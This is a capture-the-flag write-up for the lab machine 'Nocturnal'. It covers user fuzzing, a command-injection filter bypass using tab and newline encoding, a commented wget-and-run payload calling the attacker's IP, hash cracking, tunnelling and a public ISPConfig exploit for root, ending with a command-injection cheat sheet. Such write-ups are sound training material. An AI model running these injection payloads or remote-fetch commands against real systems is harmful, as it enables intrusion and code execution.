# Enumeration

| Property              | Value        |
| --------------------- | ------------ |
| IP                    | 10.10.11.64  |
| OS family             | Linux        |
| Ports                 | 22,80        |
| Domain                |              |
| Hostname              |              |
| Web server            | nginx/1.18.0 |
| Web server language   | PHP          |
| Web server frameworks |              |

## Foothold
Initial enumeration
- Interesting ports: 22,80

HTTP
- Register/login available
- Interesting files found with `feroxbuster`
	- http://nocturnal.htb/uploads.txt
	- uploads2.txt
	- http://nocturnal.htb/uploads_user.txt
	- http://nocturnal.htb/backups
	- /view.php
	- /admin.php -> might be able to steal session cookie from somewhere
- File uploading/browsing/fuzzing
	- `Invalid file type. pdf, doc, docx, xls, xlsx, odt are allowed`
	- Upload is stored as http://nocturnal.htb/view.php?username=duncan&file=revysimple.php.pdf -> need PHPSESSID to access the file 
	- Browsing to http://nocturnal.htb/view.php?username=aaaaa&file=test.pdf gives me "user not found", so we can fuzz users
	- Browsing to http://nocturnal.htb/view.php?username=admin&file=test.pdf gives me "file not found" and lists all the files available for download
	- Fuzz users and filenames to find `amanda`, `admin`, and `tobias` -> `amanda` has a file called privacy.odt, which contains her password `arHkG7HAI68X8s1J` -> doesn't work for SSH, but she's an admin for the webapp
- Nocturnal admin page as `amanda`
	- Can use `/view?$page.php` to view each page's source code
	- Can use backup functionality -> download is then http://nocturnal.htb/backups/backup_2025-08-14.zip
	- Fuzz again
- Command injection vuln in admin.php
	- The chars go through `htmlspecialchars`, which removes &'><"
	- Blacklisted: `[;, &, |, $, ' ', ``, {, }, &&]`
		- Still have newline, tab, dot
		- If we can just create a space/IFS/tab or something, then we can decide the contents of the zip file
		- Password to get contents of the parent dir: `testpass%09backups/backup_2025-08-15.zip%09..%0A`
		- Can also abuse `%09` and `%0A` to get a reverse shell going

Commands
```bash
nmapy $ip

curl -I http://$ip  # Add nocturnal.htb to /etc/hosts
fb http://nocturnal.htb -x php,txt -d 2  # Finds backups dir
gobuster vhost -u http://nocturnal.htb -w $SUBDOMS100k --append-domain nocturnal.htb
feroxbuster --url http://nocturnal.htb -x php,txt -d 2 -w /usr/share/seclists/Discovery/Web-Content/Common-DB-Backups.txt -b 'PHPSESSID=o7714stgo801tedfck88t4ua5c'

# Fuzzing for other users' uploaded files and their usernames
# Allowed extensions: .pdf,.doc,.docx,.xls,.xlsx,.odt
ffuf -u 'http://nocturnal.htb/view.php?username=FUZZ&file=test.pdf' -w /usr/share/seclists/Usernames/Names/names.txt -b 'PHPSESSID=o7714stgo801tedfck88t4ua5c' -fs 2985  # Finds admin,amanda,tobias
# GET 'http://nocturnal.htb/view.php?username=amanda&file=privacy.odt'
pandoc -t plain privacy.odt  # Finds amanda:`arHkG7HAI68X8s1J`

# Fuzzing backup files
ffuf -u 'http://nocturnal.htb/backups/FUZZ' -w backup_filenames.txt -b 'PHPSESSID=o7714stgo801tedfck88t4ua5c' # Didn't find anything

# Checking the PHP code for vulns
opengrep scan -f opengrep-rules/php backupfiles  # Finds command injection vuln in the backup creation command
# Backup password: a;wget http://10.10.14.16/revy.elf -O /tmp/revy;chmod +x /tmp/revy; /tmp/revy; -> doesn't work because the code checks it first

# Reverse shell command injection isn't working out -> try to get the local DB file at ../nocturnal_database/nocturnal_database.db
# Tab = %09, newline = %0A
# Zip command: $command = "zip -x './backups/*' -r -P " . $password"
# -> zip -r -P testpass $zipfile_name $zip_target_files
# -> password in Burp: testpass	backups/backup_2025-08-15.zip	..%0A
# Success with that password! -> got a ZIP file with the parent dir
sqlite3 nocturnal_database.db
.tables
select * from users;  # Got user hashes
john --format=Raw-MD5 --wordlist=$ROCKYOU user_hashes.txt  # tobias:slowmotionapocalypse
ssh tobias@$ip  # slowmotionapocalypse works!

```
## Privilege escalation

| Property       | Value              |
| -------------- | ------------------ |
| Internal ports |                    |
| Processes      |                    |
| Architecture   | x86_64             |
| Kernel version | 5.4.0-212-generic  |
| OS name        | Ubuntu 20.04.6 LTS |
| Mounts         |                    |
| Hostname       |                    |
Logged in as `tobias`
- `root` is running...
	- `python3 /usr/bin/networkd-dispatcher`
	- a `sendmail` command
	- a `php` server on localhost:8080 -> webapp running from /var/www/ispconfig
- Port 25, 587 are email ports
- Port 8080 is an ISPConfig webapp
	- PHP 7.4
	- Might be ISPConfig 3.2, but not sure
	- admin:slowmotionapocalypse works for login credentials
	- "Help" tab gives us version 3.2.10p1 -> Googling finds https://github.com/bipbopbup/CVE-2023-46818-python-exploit.git
- Port 3306(0) is for MySQL
- Interesting files
	- `/var/backups/sendmail.cf.bak`
	- `/var/backups/sendmail.mc.bak`
	- `/var/mail/*`
	- `/var/log/mail.log`
- Linpeas says the host is vulnerable to CVE-2021-3560 (Polkit)
	- Tried https://github.com/swapravo/polkadots to exploit it but didn't work
	- Also tried to exploit this CVE with `traitor` from https://github.com/liamg/traitor -> `./traitor -p --exploit polkit:CVE-2021-3560` on the target -> also didn't work
	- Probably a dead end, should check out interesting files and attempt to exploit ISPConfig

Commands
```bash
chisel server -p 8000 --reverse # Local
chisel client 10.10.14.16:8000 R:socks # On target

# As tobias on target
find / -name "*ispconfig*" 2>/dev/null
cat /var/www/php-fcgi-scripts/ispconfig/.php-fcgi-starter  # Some ISP
sudo -V  # 1.8.31

ddgr sudo 1.8.31 exploit  # Apparently CVE-2021-3156 -> only works for certain configs where `sudoedit -s Y` asks for your password, which is not the case here
searchsploit ispconfig  # Many exploits, and we have authenticated access as admin:slowmotionapocalypse

# Exploiting ISPConfig 3.2.10 vuln
git clone https://github.com/bipbopbup/CVE-2023-46818-python-exploit.git
python3 exploit.py http://127.0.0.1:8080 admin slowmotionapocalypse  # Works for root shell!
```
# Data
Users

| Username  | Password               | Hash | Email | Comments |
| --------- | ---------------------- | ---- | ----- | -------- |
| amanda    | `arHkG7HAI68X8s1J`     |      |       |          |
| tobias    | `slowmotionapocalypse` |      |       |          |
| admin     |                        |      |       |          |
| ispconfig |                        |      |       |          |
| ispapps   |                        |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 5382c603442113ce1b804f967320a352 |
| -------- | -------------------------------- |
| root.txt | cbab5a4af8c5b53a0059a94011050d88 |
# Lessons learned
Web fuzzing
- Don't only use `feroxbuster`/`gobuster`/`ffuf`/etc., but also browse to the page manually to see what kind of response you're getting

`tldr` page TODOs
- `opengrep`
- `gobuster fuzz`
- `ffuf`

Command injection
- Don't need to go straight for a reverse shell -> try other options first if a full reverse shell command seems overly complicated or challenging
	- Local file inclusion or file download
	- File upload
- Bypassing character restrictions
	- Consider base64 payload
	- Consider requirements for (1) chaining commands and (2) executing a command itself
	- Chaining commands: ; \n(%0A)
	- Executing a command: \t(%09) {IFS} $() tilde

Misc
- When you discover a new auth-protected service, Just retry all passwords for admin and root, and try all your known user:password combinations
- Segments that took too long
	- Command injection: restudy the possibilities, and be aware of the full command you need to execute
	- Choosing the right privilege escalation vector: kernel exploits and "maybe vulnerable" built-in tool exploits should be a last resort -> first attempt after finding a service with `ps auxww` or `ss -ltn` should be to try and exploit that service with a public exploit, or directly through the service if it appears trivial

Command injection cheat sheet
Characters for command chaining
```bash
# Direct chaining
;
\n  # %0A in URL encoding
&
# Chaining depending on the first command's success/failure
&&
||
```

Characters that aid you in actually executing the command
```bash
\t  # %09 in URL encoding
${IFS}
' '  # Whitespace

# Less certain or only applicable in certain contexts
\n
```